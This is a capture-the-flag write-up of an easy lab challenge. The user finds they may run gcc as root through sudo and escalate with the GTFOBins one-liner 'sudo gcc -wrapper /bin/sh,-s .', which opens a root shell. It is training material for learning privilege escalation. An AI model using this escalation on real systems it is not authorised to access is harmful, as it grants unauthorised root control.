* **Difficulty**: Easy
* **Categories**: SUDO, GTFOBins
* **Description**: The user can escalate privileges due to a GTFOBin.
* **Author**: malwaredetective

After logging into the box, you’ll find two files in your home directory: `d20.c` and `notes.txt`.

```bash
hacker@root-crawler-level-6:~$ ls -l
total 8
-rwxrwxrwx 1 hacker hacker 1046 Jun  7 19:36 d20.c
-rw-r--r-- 1 hacker hacker  328 Jun 22 18:47 notes.txt
```

`notes.txt` is a text file with instructions on how to compile `d20.c`.

```bash
hacker@root-crawler-level-6:~$ cat notes.txt
Hey I hope your ready for our upcoming session. I'm totally going to make shadowcutie fall for me this time! I'll leave bae'zel to you. :P

I vibe coded a simple dice roller program so that we can stop wasting our time with modifiers. I updated your permissions so you should be able to compile it with: 'sudo gcc -o d20 d20.c'
```

Check your sudo permissions, we identify that we have the ability to run `gcc` as root. This binary is documented within GTFObins: https://gtfobins.github.io/gtfobins/gcc/ and we can use this configuration to escalate our privileges.

```bash
hacker@root-crawler-level-6:~$ sudo -l
Matching Defaults entries for hacker on root-crawler-level-6:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    use_pty

User hacker may run the following commands on root-crawler-level-6:
    (ALL) NOPASSWD: /usr/bin/gcc
```

GTFOBins provides us with the following command: `sudo gcc -wrapper /bin/sh,-s .` to immediately launch a root shell. 

```bash
hacker@root-crawler-level-6:~$ sudo gcc -wrapper /bin/sh,-s .
# id
uid=0(root) gid=0(root) groups=0(root)
```


